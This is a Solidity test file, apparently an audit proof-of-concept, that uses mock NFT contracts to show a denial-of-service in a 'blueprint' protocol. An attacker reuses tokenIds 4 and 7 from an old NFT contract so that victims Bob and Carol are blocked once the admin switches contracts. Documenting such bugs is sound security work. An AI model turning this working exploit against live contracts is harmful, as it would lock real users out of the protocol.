// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_26_L04b1b2_r3 is ExhibitHarness {
    MockERC721 private oldNft;
    MockERC721 private newNft;

    address private constant BOB = address(0xB0B);
    address private constant CAROL = address(0xCA201);
    address private alice;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("dos_blocked", 1);

        alice = vm.addr(0xA11CE);

        _victim(BOB);
        _victim(CAROL);
        _attacker(alice);
        _protocol(address(blueprint));

        oldNft = new MockERC721();
        newNft = new MockERC721();

        // Alice owns tokenId 4 and 7 on the old contract.
        oldNft.mint(alice, 4);
        oldNft.mint(alice, 7);
        // Bob owns tokenId 4 on the new contract; Carol owns tokenId 7.
        newNft.mint(BOB, 4);
        newNft.mint(CAROL, 7);
        // Fresh unused tokens for the "before" probes.
        newNft.mint(BOB, 5);
        newNft.mint(CAROL, 8);

        blueprint.setNFTContractAddress(address(oldNft));

        // Bob and Carol establish their project contexts first.
        vm.prank(BOB);
        blueprint.createProjectID();
        vm.prank(CAROL);
        blueprint.createProjectID();

        // ---- First collision: tokenId 4 ----
        blueprint.setNFTContractAddress(address(newNft));
        bool okBefore1 = _probeCreateAgent("bobProbe", BOB, keccak256("bob-probe-1"), 5);

        blueprint.setNFTContractAddress(address(oldNft));
        vm.prank(alice);
        blueprint.createAgentWithNFT(keccak256("alice-old-4"), "proposalA", address(0), "url", 4);

        blueprint.setNFTContractAddress(address(newNft));
        bool okAfter1 = _probeCreateAgent("bobProbe", BOB, keccak256("bob-probe-2"), 4);

        assertTrue(okBefore1, "before probe 1 should succeed");
        assertFalse(okAfter1, "Bob should be blocked on new NFT contract due to tokenId 4 collision");

        // ---- Repeatability: tokenId 7 with a different victim (Carol) ----
        blueprint.setNFTContractAddress(address(newNft));
        bool okBefore2 = _probeCreateAgent("carolProbe", CAROL, keccak256("carol-probe-1"), 8);

        blueprint.setNFTContractAddress(address(oldNft));
        vm.prank(alice);
        blueprint.createAgentWithNFT(keccak256("alice-old-7"), "proposalB", address(0), "url", 7);

        blueprint.setNFTContractAddress(address(newNft));
        bool okAfter2 = _probeCreateAgent("carolProbe", CAROL, keccak256("carol-probe-2"), 7);

        assertTrue(okBefore2, "before probe 2 should succeed");
        assertFalse(okAfter2, "Carol should be blocked on new NFT contract due to tokenId 7 collision");
    }

    function _probeCreateAgent(string memory label, address user, bytes32 projectId, uint256 tokenId)
        private
        returns (bool)
    {
        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("createAgentWithNFT(bytes32,string,address,string,uint256)")),
            projectId,
            "proposal",
            address(0),
            "url",
            tokenId
        );

        vm.prank(user);
        return _probe(label, address(blueprint), data);
    }
}
